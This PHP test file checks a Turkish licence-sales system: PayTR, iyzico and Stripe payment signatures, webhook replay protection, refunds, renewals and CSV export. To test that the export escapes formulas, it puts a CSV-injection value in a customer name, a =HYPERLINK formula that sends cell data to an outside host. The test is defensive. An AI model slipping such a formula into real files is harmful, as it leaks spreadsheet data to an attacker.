<?php
/** Satış, ödeme sağlayıcıları ve dış satış bağlantısı testleri: php tests/sales-test.php */

require __DIR__ . '/../src/Core.php';
require __DIR__ . '/../src/Sales.php';
require __DIR__ . '/../src/Payments.php';

use Vernuko\License\{Checkout, Db, Error, ExternalSales, Http, Iyzico, Issuer, Keys, MagicLink, Orders, Paytr, PdoDb, Plan, Plugin, Products, Signer, Stripe, Validate, WpDb};

$failures = 0;
$count = 0;
function check(bool $ok, string $what): void
{
    global $failures, $count;
    $count++;
    if (!$ok) {
        $failures++;
        fwrite(STDERR, "FAIL: $what\n");
    }
}

final class FakeHttp implements Http
{
    public array $calls = [];
    /** @var callable */
    public $respond;

    public function post(string $url, array $headers, string|array $body): array
    {
        $this->calls[] = [$url, $headers, $body];
        return ($this->respond)($url, $headers, $body);
    }

    public function get(string $url, array $headers): array
    {
        $this->calls[] = [$url, $headers, null];
        return ($this->respond)($url, $headers, null);
    }
}

[$pem] = Signer::generate();
$now = 1794466800; // 2026-11-13T07:00:00Z
$clock = static function () use (&$now): int {
    return $now;
};
$db = new PdoDb(new PDO('sqlite::memory:'));
$db->createSchema();
$issuer = new Issuer($db, Signer::fromPem($pem, 'k1'), random_bytes(32), clock: $clock);
$orders = new Orders($db, $issuer);
$plan = new Plan('yillik', 'Vernuko Yıllık', 499000, 'new', 'Standart', 2, 365);
$renewal = new Plan('yenileme', 'Vernuko Yenileme', 399000, 'renewal', 'Standart', 2, 365);
$form = ['name' => 'Işıl Güzel', 'email' => 'isil@example.com', 'phone' => '0532 123 45 67', 'company' => 'Işıl Güzellik Ltd.', 'tax_office' => 'Kadıköy', 'tax_number' => '', 'address' => 'Moda Cd. 1', 'city' => 'İstanbul'];

// Doğrulamalar
check(Validate::tckn('10000000146') && !Validate::tckn('10000000147'), 'TCKN');
check(Validate::vkn('0000000001') && !Validate::vkn('0000000002'), 'VKN');
check(Validate::phone('0532 123 45 67') === '+905321234567' && Validate::phone('123') === null, 'telefon');
try {
    $orders->create($plan, 'paytr', ['name' => 'X'] + $form, null, '1.2.3.4');
    check(false, 'eksik ad reddedilmeli');
} catch (Error $e) {
    check($e->errorCode === 'order.invalid' && str_contains($e->getMessage(), 'Ad ve soyad'), 'eksik ad mesajı');
}

// ---------------- PayTR
$http = new FakeHttp();
$paytr = new Paytr($http, '123456', 'KEY123', 'SALT456', testMode: true);
$http->respond = fn () => [200, '{"status":"success","token":"tok-paytr"}'];
$order = $orders->create($plan, 'paytr', $form, null, '81.2.3.4');
check(preg_match('/^VK[0-9A-F]{20}$/', $order['id']) === 1, 'sipariş no harf+rakam (PayTR kuralı)');
check($paytr->iframeToken($order, $plan, 'https://site/ok', 'https://site/fail') === 'tok-paytr', 'PayTR token');
$sent = $http->calls[0][2];
$hashStr = '123456' . '81.2.3.4' . $order['id'] . 'isil@example.com' . '499000' . $sent['user_basket'] . '0' . '0' . 'TL' . '1';
check($sent['paytr_token'] === base64_encode(hash_hmac('sha256', $hashStr . 'SALT456', 'KEY123', true)), 'paytr_token belgedeki formülle');
check(json_decode(base64_decode($sent['user_basket']), true) === [['Vernuko Yıllık', '4990.00', 1]], 'sepet biçimi');
check(!isset($sent['merchant_key']) && !isset($sent['merchant_salt']), 'sırlar istekte gönderilmez');

$notify = static function (string $oid, string $status, string $total, string $key = 'KEY123', string $salt = 'SALT456') {
    return ['merchant_oid' => $oid, 'status' => $status, 'total_amount' => $total, 'payment_amount' => '499000', 'currency' => 'TL',
        'hash' => base64_encode(hash_hmac('sha256', $oid . $salt . $status . $total, $key, true))];
};
try {
    $paytr->notification(['hash' => 'x'] + $notify($order['id'], 'success', '499000'));
    check(false, 'sahte hash reddedilmeli');
} catch (Error $e) {
    check($e->errorCode === 'pay.paytr_hash', 'sahte bildirim reddedildi');
}
$n = $paytr->notification($notify($order['id'], 'success', '499000'));
$r = $orders->paid($n['orderId'], 'paytr', 'paytr', $n['totalKurus'], $n['currency'], $plan);
check($r['order']['status'] === 'paid' && count($r['licenses']) === 1 && (int) $r['licenses'][0]['max_devices'] === 2, 'PayTR ödemesi → 1 lisans');
$r2 = $orders->paid($n['orderId'], 'paytr', 'paytr', $n['totalKurus'], $n['currency'], $plan);
check(count($r2['licenses']) === 1 && count($issuer->licenses('isil@example.com')) === 1, 'tekrar gelen bildirim ikinci lisans üretmez');
check($r['granted'] === true && $r2['granted'] === false, 'e-posta yalnızca ilk onayda');

// Eksik ödeme lisans üretmez
$cheap = $orders->create($plan, 'paytr', $form, null, '81.2.3.4');
try {
    $orders->paid($cheap['id'], 'paytr', 'paytr', 100, 'TRY', $plan);
    check(false, 'eksik tutar reddedilmeli');
} catch (Error $e) {
    check($e->errorCode === 'order.amount' && $orders->find($cheap['id'])['status'] === 'mismatch' && $issuer->orderLicenses('own:' . $cheap['id']) === [], 'eksik tutar → lisans yok');
}
// Taksit faizi (fazla tutar) kabul
$inst = $orders->create($plan, 'paytr', $form, null, '81.2.3.4');
check(count($orders->paid($inst['id'], 'paytr', 'paytr', 520000, 'TRY', $plan)['licenses']) === 1, 'taksit farkıyla fazla ödeme kabul');

// ---------------- iyzico
$http = new FakeHttp();
$iyz = new Iyzico($http, 'APIKEY', 'SECRET', Iyzico::SANDBOX);
check(Iyzico::price('50.00') === '50' && Iyzico::price('10.510') === '10.51' && Iyzico::price(10.5105) === '10.5105' && Iyzico::kurusToPrice(499000) === '4990' && Iyzico::kurusToPrice(499050) === '4990.5', 'iyzico fiyat biçimi');
$order = $orders->create($plan, 'iyzico', $form + ['tax_number' => ''], null, '81.2.3.4');
$http->respond = function (string $url, array $h, $body) use ($order) {
    $token = 'tok-iyz';
    return [200, json_encode(['status' => 'success', 'token' => $token, 'conversationId' => $order['id'], 'paymentPageUrl' => 'https://sandbox-cpp.iyzipay.com?token=' . $token,
        'signature' => hash_hmac('sha256', $order['id'] . ':' . $token, 'SECRET')])];
};
$started = $iyz->initialize($order, $plan, 'https://site/geri', '11111111111');
check(str_starts_with($started['url'], 'https://sandbox-cpp.iyzipay.com') && $started['token'] === 'tok-iyz', 'iyzico ödeme sayfası adresi ve token');
$orders->setProviderToken($order['id'], $started['token']);
check($orders->find($order['id'])['provider_token'] === 'tok-iyz', 'token siparişte saklandı (müşteri dönmezse sonradan sorulur)');
[$callUrl, $headers, $body] = $http->calls[0];
check($callUrl === 'https://sandbox-api.iyzipay.com/payment/iyzipos/checkoutform/initialize/auth/ecom', 'iyzico uç noktası');
$decoded = base64_decode(substr($headers['Authorization'], strlen('IYZWSv2 ')));
preg_match('/^apiKey:APIKEY&randomKey:([^&]+)&signature:([0-9a-f]{64})$/', $decoded, $m);
check($m && $m[2] === bin2hex(hash_hmac('sha256', $m[1] . '/payment/iyzipos/checkoutform/initialize/auth/ecom' . $body, 'SECRET', true)), 'IYZWSv2 imzası belgedeki formülle');
$req = json_decode($body, true);
check($req['price'] === '4990' && $req['paidPrice'] === '4990' && $req['basketId'] === $order['id'] && $req['basketItems'][0]['itemType'] === 'VIRTUAL' && $req['buyer']['gsmNumber'] === '+905321234567', 'iyzico istek alanları');

$result = static function (string $status, string $price, string $basketId, string $secret = 'SECRET', string $fraud = '1') {
    $r = ['status' => 'success', 'paymentStatus' => $status, 'paymentId' => '9876', 'currency' => 'TRY', 'basketId' => $basketId, 'conversationId' => $basketId,
        'paidPrice' => (float) $price, 'price' => (float) $price, 'token' => 'tok-iyz', 'fraudStatus' => (int) $fraud];
    $r['signature'] = hash_hmac('sha256', implode(':', [$status, '9876', 'TRY', $basketId, $basketId, Iyzico::price($price), Iyzico::price($price), 'tok-iyz']), $secret);
    return [200, json_encode($r)];
};
$http->respond = fn () => $result('SUCCESS', '4990.00', $order['id'], 'BASKA');
try {
    $iyz->retrieve('tok-iyz');
    check(false, 'yanlış imza reddedilmeli');
} catch (Error $e) {
    check($e->errorCode === 'pay.iyzico_signature', 'iyzico sahte sonuç reddedildi');
}
$http->respond = fn () => $result('FAILURE', '4990.00', $order['id']);
check($iyz->retrieve('tok-iyz')['paid'] === false, 'başarısız ödeme');
$http->respond = fn () => $result('SUCCESS', '4990.00', $order['id'], 'SECRET', '0');
$review = $iyz->retrieve('tok-iyz');
check($review['paid'] === false && $review['review'] === true, 'fraud incelemesindeki ödeme lisans almaz ama başarısız da sayılmaz');
$http->respond = fn () => $result('SUCCESS', '4990.00', $order['id']);
$res = $iyz->retrieve('tok-iyz');
check($res['paid'] && $res['paidKurus'] === 499000 && $res['orderId'] === $order['id'], 'iyzico sonucu doğrulandı');
$paid = $orders->paid($res['orderId'], 'iyzico', $res['paymentId'], $res['paidKurus'], $res['currency'], $plan);
check(count($paid['licenses']) === 1, 'iyzico ödemesi → lisans');
try {
    $orders->paid($res['orderId'], 'paytr', 'x', 499000, 'TRY', $plan);
    check(false, 'başka sağlayıcının onayı kabul edilmemeli');
} catch (Error $e) {
    check($e->errorCode === 'order.provider', 'sağlayıcı uyuşmazlığı');
}

// ---------------- Stripe (1.6.0): Stripe'ın kendi ödeme sayfası
$stHttp = new FakeHttp();
const STRIPE_KEY = 'sk_test_51VernukoTestKey0000';
const STRIPE_WHSEC = 'whsec_VernukoTestWebhookSecret00';
$stStripe = Stripe::fromSettings($stHttp, STRIPE_KEY, STRIPE_WHSEC);
check($stStripe !== null && $stStripe->testMode() && $stStripe->hasWebhook(), 'Stripe: deneme anahtarı ve webhook sırrı tanınır');
check(Stripe::fromSettings($stHttp, 'sk_live_51VernukoLiveKey0000')?->testMode() === false && Stripe::fromSettings($stHttp, 'rk_live_51VernukoLiveKey0000') !== null, 'Stripe: canlı ve kısıtlı (rk_) anahtar kabul edilir');
check(Stripe::fromSettings($stHttp, 'pk_test_51VernukoTestKey0000') === null && Stripe::fromSettings($stHttp, 'sk_live_...') === null && Stripe::fromSettings($stHttp, '') === null && Stripe::fromSettings($stHttp, null) === null,
    'Stripe: yayımlanabilir (pk_) anahtar, örnek değer ve boş anahtar sağlayıcıyı açmaz');
check(Stripe::fromSettings($stHttp, STRIPE_KEY, 'whsec_...')?->hasWebhook() === false && Stripe::fromSettings($stHttp, STRIPE_KEY, 'sifre-degil-12345')?->hasWebhook() === false && Stripe::fromSettings($stHttp, STRIPE_KEY)?->hasWebhook() === false,
    'Stripe: örnek ya da whsec_ ile başlamayan webhook sırrı webhook\'u açmaz (sağlayıcı açık kalır)');

$stOrder = $orders->create($plan, 'stripe', $form, null, '81.2.3.4');
$stSid = 'cs_test_a1B2c3D4e5F6g7H8';
$stHttp->respond = fn () => [200, json_encode(['id' => $stSid, 'object' => 'checkout.session', 'url' => 'https://checkout.stripe.com/c/pay/' . $stSid, 'status' => 'open', 'payment_status' => 'unpaid'])];
$stStarted = $stStripe->createSession($stOrder, $plan, 'https://site/satin-al/?vernuko_order=' . $stOrder['id'] . '&durum=ok', 'https://site/satin-al/?vernuko_order=' . $stOrder['id'] . '&durum=iptal');
check($stStarted === ['id' => $stSid, 'url' => 'https://checkout.stripe.com/c/pay/' . $stSid], 'Stripe: ödeme sayfasının adresi ve oturum numarası');
[$stCallUrl, $stHeaders, $stBody] = $stHttp->calls[0];
parse_str($stBody, $stSent);
check($stCallUrl === 'https://api.stripe.com/v1/checkout/sessions' && $stHeaders['Authorization'] === 'Bearer ' . STRIPE_KEY && $stHeaders['Content-Type'] === 'application/x-www-form-urlencoded' && $stHeaders['Idempotency-Key'] === 'vernuko-' . $stOrder['id'],
    'Stripe: uç nokta, Bearer kimliği ve sipariş başına tek istek anahtarı');
check($stSent['mode'] === 'payment' && $stSent['client_reference_id'] === $stOrder['id'] && $stSent['customer_email'] === 'isil@example.com' && $stSent['locale'] === 'tr'
    && $stSent['line_items'][0]['quantity'] === '1' && $stSent['line_items'][0]['price_data'] === ['currency' => 'try', 'unit_amount' => '499000', 'product_data' => ['name' => 'Vernuko Randevu, Vernuko Yıllık']]
    && $stSent['metadata']['order'] === $stOrder['id'] && $stSent['payment_intent_data']['metadata']['order'] === $stOrder['id'] && str_contains($stSent['payment_intent_data']['description'], $stOrder['id']),
    'Stripe: istek alanları (tutar kuruş, para birimi try, sipariş numarası oturumda ve ödemede)');
check(str_contains($stSent['success_url'], 'durum=ok') && str_contains($stSent['cancel_url'], 'durum=iptal'), 'Stripe: dönüş ve vazgeçme adresleri');
$stFlat = json_encode($stSent, JSON_UNESCAPED_UNICODE);
check(!str_contains($stFlat, 'Moda Cd') && !str_contains($stFlat, '5321234567') && !str_contains($stFlat, 'Işıl Güzel') && !str_contains($stFlat, 'Kadıköy') && !str_contains($stBody, STRIPE_KEY),
    'Stripe: adres, telefon, ad ve vergi bilgisi Stripe\'a gönderilmez; anahtar gövdede yer almaz');
$stHttp->respond = fn () => [400, '{"error":{"type":"invalid_request_error","message":"Invalid currency: try"}}'];
try {
    $stStripe->createSession($stOrder, $plan, 'https://site/ok', 'https://site/iptal');
    check(false, 'Stripe hatası bildirilmeli');
} catch (Error $e) {
    check($e->errorCode === 'pay.stripe' && str_contains($e->getMessage(), 'Invalid currency: try'), 'Stripe: ödeme sayfası açılamazsa Stripe\'ın açıklaması gösterilir');
}
$stHttp->respond = fn () => [0, ''];
try {
    $stStripe->createSession($stOrder, $plan, 'https://site/ok', 'https://site/iptal');
    check(false, 'Stripe\'a ulaşılamadı hatası bildirilmeli');
} catch (Error $e) {
    check($e->errorCode === 'pay.stripe' && str_contains($e->getMessage(), 'ulaşılamadı'), 'Stripe: ulaşılamazsa anlaşılır hata');
}
$stHttp->respond = fn () => [200, json_encode(['id' => $stSid, 'object' => 'checkout.session', 'url' => 'http://sahte.example/odeme'])];
try {
    $stStripe->createSession($stOrder, $plan, 'https://site/ok', 'https://site/iptal');
    check(false, 'https olmayan ödeme adresi reddedilmeli');
} catch (Error $e) {
    check($e->errorCode === 'pay.stripe', 'Stripe: https olmayan ödeme adresine yönlendirilmez');
}

$stSession = static fn (string $stOrderId, string $stPaymentStatus, string $stStatus, int $stTotal = 499000, string $stCurrency = 'try', string $stId = 'cs_test_a1B2c3D4e5F6g7H8'): array =>
    ['id' => $stId, 'object' => 'checkout.session', 'client_reference_id' => $stOrderId, 'payment_status' => $stPaymentStatus, 'status' => $stStatus, 'amount_total' => $stTotal, 'currency' => $stCurrency, 'payment_intent' => 'pi_3VernukoTest', 'livemode' => false];
$stHttp->calls = [];
$stHttp->respond = fn () => [200, json_encode($stSession($stOrder['id'], 'paid', 'complete'))];
$stRes = $stStripe->retrieve($stSid);
check($stHttp->calls[0][0] === 'https://api.stripe.com/v1/checkout/sessions/' . $stSid && $stHttp->calls[0][2] === null && $stHttp->calls[0][1]['Authorization'] === 'Bearer ' . STRIPE_KEY, 'Stripe: sonuç GET ile ve gizli anahtarla sorulur');
check($stRes === ['sessionId' => $stSid, 'orderId' => $stOrder['id'], 'state' => 'paid', 'paymentId' => 'pi_3VernukoTest', 'paidKurus' => 499000, 'currency' => 'TRY', 'reason' => ''], 'Stripe: ödenmiş oturum');
check(Stripe::session($stSession($stOrder['id'], 'unpaid', 'open'))['state'] === 'open' && Stripe::session($stSession($stOrder['id'], 'unpaid', 'complete'))['state'] === 'waiting'
    && Stripe::session($stSession($stOrder['id'], 'unpaid', 'expired'))['state'] === 'failed' && Stripe::session($stSession($stOrder['id'], 'no_payment_required', 'complete'))['state'] === 'waiting'
    && Stripe::session($stSession($stOrder['id'], 'unpaid', 'complete'), 'checkout.session.async_payment_failed')['state'] === 'failed',
    'Stripe: yalnızca payment_status "paid" ödenmiş sayılır (açık, bekleyen, süresi dolmuş, sonradan reddedilmiş ayrılır)');
try {
    $stStripe->retrieve('../v1/customers');
    check(false, 'oturum numarası biçimi denetlenmeli');
} catch (Error $e) {
    check($e->errorCode === 'pay.stripe_session' && count($stHttp->calls) === 1, 'Stripe: oturum numarası biçiminde olmayan değerle istek yapılmaz');
}
$stHttp->respond = fn () => [200, json_encode($stSession($stOrder['id'], 'paid', 'complete', stId: 'cs_test_BASKAOTURUM0001'))];
try {
    $stStripe->retrieve($stSid);
    check(false, 'başka oturumun yanıtı reddedilmeli');
} catch (Error $e) {
    check($e->errorCode === 'pay.stripe', 'Stripe: sorulan oturumdan başkasının yanıtı kabul edilmez');
}

// Sipariş kaydı
$stPlanOfAny = static fn (array $stO): Plan => Orders::planFor($stO, []);
$stHttp->respond = fn () => [200, json_encode($stSession($stOrder['id'], 'unpaid', 'open'))];
check($orders->settleStripe($stStripe, $stOrder['id'], $stSid, $stPlanOfAny) === 'unknown' && $orders->find($stOrder['id'])['status'] === 'pending', 'Stripe: müşteri ödemeyi bitirmediyse sipariş bekler');
$stHttp->respond = fn () => [500, 'oops'];
check($orders->settleStripe($stStripe, $stOrder['id'], $stSid, $stPlanOfAny) === 'unknown' && $orders->find($stOrder['id'])['status'] === 'pending', 'Stripe: ulaşılamazsa sipariş olduğu gibi kalır');
$stOther = $orders->create($plan, 'stripe', $form, null, '81.2.3.4');
$stHttp->respond = fn () => [200, json_encode($stSession($stOther['id'], 'paid', 'complete'))];
check($orders->settleStripe($stStripe, $stOrder['id'], $stSid, $stPlanOfAny) === 'unknown' && $orders->find($stOrder['id'])['status'] === 'pending' && $orders->find($stOther['id'])['status'] === 'pending',
    'Stripe: başka siparişin oturumu bu siparişi ödenmiş yapmaz');
$stHttp->respond = fn () => [200, json_encode($stSession($stOrder['id'], 'unpaid', 'complete'))];
check($orders->settleStripe($stStripe, $stOrder['id'], $stSid, $stPlanOfAny) === 'review' && $orders->find($stOrder['id'])['status'] === 'pending', 'Stripe: kesinleşmemiş ödeme lisans almaz, sipariş bekler');
$stStripeMails = 0;
$stHttp->respond = fn () => [200, json_encode($stSession($stOrder['id'], 'paid', 'complete'))];
$stOutcome = $orders->settleStripe($stStripe, $stOrder['id'], $stSid, $stPlanOfAny, function (array $r) use (&$stStripeMails): void {
    $stStripeMails += $r['granted'] ? 1 : 0;
});
$stRow = $orders->find($stOrder['id']);
check($stOutcome === 'paid' && $stRow['status'] === 'paid' && $stRow['provider_ref'] === 'pi_3VernukoTest' && count($issuer->orderLicenses('own:' . $stOrder['id'])) === 1 && $stStripeMails === 1, 'Stripe ödemesi → 1 lisans, ödeme numarası kayıtta');
$orders->settleStripe($stStripe, $stOrder['id'], $stSid, $stPlanOfAny, function (array $r) use (&$stStripeMails): void {
    $stStripeMails += $r['granted'] ? 1 : 0;
});
check(count($issuer->orderLicenses('own:' . $stOrder['id'])) === 1 && $stStripeMails === 1, 'Stripe: yeniden sorulan ödenmiş sipariş ikinci lisans ve ikinci e-posta üretmez');
$stShort = $orders->create($plan, 'stripe', $form, null, '81.2.3.4');
$stHttp->respond = fn () => [200, json_encode($stSession($stShort['id'], 'paid', 'complete', 100))];
check($orders->settleStripe($stStripe, $stShort['id'], $stSid, $stPlanOfAny) === 'unmatched' && $orders->find($stShort['id'])['status'] === 'mismatch' && $issuer->orderLicenses('own:' . $stShort['id']) === [], 'Stripe: eksik tutar lisans üretmez, yöneticiye bildirilir');
$stUsd = $orders->create($plan, 'stripe', $form, null, '81.2.3.4');
$stHttp->respond = fn () => [200, json_encode($stSession($stUsd['id'], 'paid', 'complete', 499000, 'usd'))];
check($orders->settleStripe($stStripe, $stUsd['id'], $stSid, $stPlanOfAny) === 'unmatched' && $issuer->orderLicenses('own:' . $stUsd['id']) === [], 'Stripe: başka para birimiyle ödeme lisans üretmez');
$stExpired = $orders->create($plan, 'stripe', $form, null, '81.2.3.4');
$stHttp->respond = fn () => [200, json_encode($stSession($stExpired['id'], 'unpaid', 'expired'))];
check($orders->settleStripe($stStripe, $stExpired['id'], $stSid, $stPlanOfAny) === 'failed' && $orders->find($stExpired['id'])['status'] === 'failed', 'Stripe: süresi dolan ödeme sayfası siparişi başarısız yapar');
try {
    $orders->paid($stOrder['id'], 'iyzico', 'x', 499000, 'TRY', $plan);
    check(false, 'başka sağlayıcının onayı kabul edilmemeli');
} catch (Error $e) {
    check($e->errorCode === 'order.provider', 'Stripe siparişi başka sağlayıcının onayıyla ödenmez');
}

// Webhook imzası (docs.stripe.com/webhooks, "verify manually")
$stSign = static fn (string $stPayload, int $stT, string $stSecret = STRIPE_WHSEC): string => 't=' . $stT . ',v1=' . hash_hmac('sha256', $stT . '.' . $stPayload, $stSecret);
$stHooked = $orders->create($plan, 'stripe', $form, null, '81.2.3.4');
$stEvent = json_encode(['id' => 'evt_1', 'object' => 'event', 'type' => 'checkout.session.completed', 'data' => ['object' => $stSession($stHooked['id'], 'paid', 'complete')]]);
$stParsed = $stStripe->event($stEvent, $stSign($stEvent, $now), $now);
check($stParsed !== null && $stParsed['state'] === 'paid' && $stParsed['orderId'] === $stHooked['id'] && $stParsed['paidKurus'] === 499000, 'Stripe webhook: imzası doğru olay okunur');
check($stStripe->event($stEvent, 't=' . $now . ',v1=' . str_repeat('0', 64) . ',v1=' . hash_hmac('sha256', $now . '.' . $stEvent, STRIPE_WHSEC) . ',v0=eski', $now)['state'] === 'paid', 'Stripe webhook: birden çok v1 imzasından biri tutarsa yeter (sır yenilenirken)');
$stRefused = static function (string $stPayload, string $stHeader, int $stAt) use ($stStripe): string {
    try {
        $stStripe->event($stPayload, $stHeader, $stAt);
        return 'kabul edildi';
    } catch (Error $e) {
        return $e->status . ' ' . $e->errorCode;
    }
};
check($stRefused($stEvent, $stSign($stEvent, $now, 'whsec_BaskaBirSir0000000000'), $now) === '400 pay.stripe_signature', 'Stripe webhook: başka sırla imzalanmış olay reddedilir');
check($stRefused(str_replace('499000', '1', $stEvent), $stSign($stEvent, $now), $now) === '400 pay.stripe_signature', 'Stripe webhook: gövdesi değiştirilmiş olay reddedilir');
check($stRefused($stEvent, $stSign($stEvent, $now - 301), $now) === '400 pay.stripe_signature' && $stRefused($stEvent, $stSign($stEvent, $now + 301), $now) === '400 pay.stripe_signature' && $stStripe->event($stEvent, $stSign($stEvent, $now - 299), $now) !== null,
    'Stripe webhook: 5 dakikadan eski (ya da ileri) olay yeniden oynatılamaz');
check($stRefused($stEvent, '', $now) === '400 pay.stripe_signature' && $stRefused($stEvent, 'v1=' . hash_hmac('sha256', $now . '.' . $stEvent, STRIPE_WHSEC), $now) === '400 pay.stripe_signature' && $stRefused($stEvent, 't=abc,v1=x', $now) === '400 pay.stripe_signature',
    'Stripe webhook: imzasız ya da zaman damgasız istek reddedilir');
check($stRefused($stEvent, 't=' . $now . ',v1=' . hash_hmac('sha256', $now . '.' . $stEvent, STRIPE_WHSEC) . ',payload=' . $stEvent, $now) === 'kabul edildi', 'Stripe webhook: imzalanmamış ek alanlar sonucu değiştirmez');
try {
    Stripe::fromSettings($stHttp, STRIPE_KEY)->event($stEvent, $stSign($stEvent, $now), $now);
    check(false, 'webhook sırrı yokken olay kabul edilmemeli');
} catch (Error $e) {
    check($e->status === 503, 'Stripe webhook: sır tanımlı değilken hiçbir olay kabul edilmez');
}
$stOtherEvent = json_encode(['id' => 'evt_2', 'type' => 'charge.refunded', 'data' => ['object' => ['object' => 'charge', 'id' => 'ch_1']]]);
check($stStripe->event($stOtherEvent, $stSign($stOtherEvent, $now), $now) === null && $stStripe->event('{}', $stSign('{}', $now), $now) === null, 'Stripe webhook: ödeme sayfasıyla ilgisi olmayan olay yok sayılır');
check($orders->settleStripeSession($stParsed, null, $stPlanOfAny) === 'paid' && $orders->find($stHooked['id'])['status'] === 'paid' && count($issuer->orderLicenses('own:' . $stHooked['id'])) === 1, 'Stripe webhook: ödeme olayı siparişi öder ve lisansı verir');
check(Orders::isOrderId($stHooked['id']) && !Orders::isOrderId('') && !Orders::isOrderId('musteri-42') && !Orders::isOrderId($stHooked['id'] . "\n"), 'sipariş numarası biçimi');

// ---------------- Yenileme ve iade
$key = $issuer->keyFor($paid['licenses'][0]['id']);
$before = (int) $paid['licenses'][0]['paid_until'];
$ro = $orders->create($renewal, 'paytr', $form, strtolower($key), '81.2.3.4');
$rr = $orders->paid($ro['id'], 'paytr', 'p', 399000, 'TRY', $renewal);
check(count($rr['renewed']) === 1 && (int) $rr['renewed'][0]['paid_until'] === $before + 365 * 86400, 'yenileme siparişi süre ekler');
$orders->refunded($ro['id'], 'yönetici');
check((int) $issuer->license($paid['licenses'][0]['id'])['paid_until'] === $before && $orders->find($ro['id'])['status'] === 'refunded', 'yenileme iadesi');
try {
    $orders->create($renewal, 'paytr', $form, 'VRNK-00000-00000-00000-00000', '81.2.3.4');
    check(false, 'bilinmeyen anahtarla yenileme reddedilmeli');
} catch (Error $e) {
    check(str_contains($e->getMessage(), 'Yenilenecek lisans'), 'bilinmeyen anahtar');
}
$orders->refunded($order['id'], 'yönetici');
check($issuer->license($paid['licenses'][0]['id'])['status'] === 'cancelled', 'satış iadesi lisansı bitirir');
$csv = $orders->csv($now - 86400, $now + 86400);
check(str_contains($csv, 'Işıl Güzellik Ltd.') && str_contains($csv, '4990,00') && str_contains($csv, 'İade'), 'muhasebe CSV');

// ---------------- Dış sistem satış bağlantısı
$secret = str_repeat('s', 40);
$ext = new ExternalSales($issuer, $secret);
$body = json_encode(['saleId' => 'shop-1001', 'kind' => 'new', 'customerName' => 'Dış Müşteri', 'email' => 'dis@example.com', 'edition' => 'Pro', 'devices' => 3, 'days' => 30]);
[$st] = $ext->handle('v1/sales', 't=' . $now . ',v1=' . str_repeat('0', 64), $body);
check($st === 401, 'imzasız dış satış reddedildi');
[$st] = $ext->handle('v1/sales', ExternalSales::sign($secret, $body, $now - 600), $body);
check($st === 401, 'eski imza reddedildi');
[$st, $a] = $ext->handle('v1/sales', ExternalSales::sign($secret, $body, $now), $body);
check($st === 200 && Keys::normalize($a['licenseKey']) !== null && $a['devices'] === 3, 'dış satış → lisans');
[, $b] = $ext->handle('v1/sales', ExternalSales::sign($secret, $body, $now), $body);
check($b['licenseId'] === $a['licenseId'], 'aynı saleId tekrar → aynı lisans');
$renewBody = json_encode(['saleId' => 'shop-1002', 'kind' => 'renewal', 'licenseKey' => $a['licenseKey'], 'days' => 30]);
[$st, $c] = $ext->handle('v1/sales', ExternalSales::sign($secret, $renewBody, $now), $renewBody);
check($st === 200 && $c['licenseId'] === $a['licenseId'] && $c['paidUntilUtc'] === Issuer::iso($now + 60 * 86400), 'dış yenileme');
$revoke = json_encode(['saleId' => 'shop-1001']);
[$st, $d] = $ext->handle('v1/sales/revoke', ExternalSales::sign($secret, $revoke, $now), $revoke);
check($st === 200 && $d['revoked'] === 1 && $issuer->license($a['licenseId'])['status'] === 'cancelled', 'dış iade');
[$st] = $ext->handle('v1/sales', ExternalSales::sign($secret, $body, $now), $body);
check($st === 409, 'iade edilmiş satış yeniden lisans üretmez');

// ---------------- İnceleme bulguları (1.2.0)
check(Plan::parsePrice('4.990,00') === 499000 && Plan::parsePrice('4990') === 499000 && Plan::parsePrice('4.990') === 499000 && Plan::parsePrice('49,90') === 4990, 'fiyat: Türkçe biçim');
check(Plan::parsePrice('49.90') === 4990 && Plan::parsePrice('1499.9') === 149990, 'fiyat: nokta ondalık (eskiden 100 kat oluyordu)');
check(Plan::parsePrice('1.5.0') === null && Plan::parsePrice('abc') === null && Plan::parsePrice('') === null, 'fiyat: belirsiz giriş reddedilir');

$snapOrder = $orders->create($plan, 'paytr', $form, null, '81.2.3.4');
$edited = ['yillik' => new Plan('yillik', 'Yıllık', 999900, 'new', 'Pro', 9, 30)];
$frozen = Orders::planFor($snapOrder, $edited);
check($frozen !== null && $frozen->devices === $plan->devices && $frozen->days === $plan->days && $frozen->edition === $plan->edition, 'sipariş, satın alındığı andaki paketi alır (sonradan değişen paket değil)');
check(Orders::planFor($snapOrder, []) !== null, 'paket silinse de ödenen sipariş lisansını alır');

$evil = $orders->create($plan, 'paytr', ['name' => '=HYPERLINK("https://kotu/?"&A2,"Detay") X'] + $form, null, '81.2.3.4');
$orders->paid($evil['id'], 'paytr', 'paytr:' . $evil['id'], 499000, 'TRY', $plan);
$csv = $orders->csv(0, PHP_INT_MAX, new DateTimeZone('Europe/Istanbul'));
check(str_contains($csv, "\"'=HYPERLINK") && !str_contains($csv, ';"=HYPERLINK'), 'CSV formül olarak çalışmaz');
check(str_contains($csv, '"05321234567"'), 'CSV telefon yerel biçimde (başında + yok)');
$late = $orders->create($plan, 'paytr', $form, null, '81.2.3.4');
$orders->paid($late['id'], 'paytr', 'paytr:' . $late['id'], 499000, 'TRY', $plan);
$db->execute('UPDATE {orders} SET paid_at = ? WHERE id = ?', [gmmktime(22, 30, 0, 11, 30, 2026), $late['id']]);
$december = (new DateTimeImmutable('2026-12-01 00:00:00', new DateTimeZone('Europe/Istanbul')))->getTimestamp();
$dec = $orders->csv($december, $december + 31 * 86400, new DateTimeZone('Europe/Istanbul'));
check(str_contains($dec, $late['id']) && str_contains($dec, '01.12.2026 01:30'), 'İstanbul saatiyle 1 Aralık 01:30 satışı Aralık CSV\'sinde');

$owned = $issuer->createLicense('Hesap Sahibi', 'sahip@example.com', 77, 'Standart', 1, 365, 'manual');
$issuer->createLicense('Misafir', 'misafir@example.com', null, 'Standart', 1, 365, 'manual');
$mine = $issuer->licenses(null, 77);
check(count($mine) === 1 && $mine[0]['customer_email'] === 'sahip@example.com', 'hesap yalnızca kendi lisanslarını görür (e-postayla eşleşme yok)');

// ---------------- Programlar (1.4.0)
$stokPlan = new Plan('stok-yillik', 'Stok yıllık', 299000, 'new', 'Standart', 1, 365, Products::STOK);
check(Plan::fromArray('x', ['name' => 'Eski paket', 'price_kurus' => 100])->product === Products::RANDEVU, '1.4.0 öncesi paket Randevu');
check(Plan::fromArray('x', ['product' => 'vernuko-yok'])->product === Products::RANDEVU, 'bilinmeyen program Randevu sayılır');
check(Plan::fromArray('x', $stokPlan->toArray())->product === Products::STOK, 'paketin programı kaydedilip geri okunur');
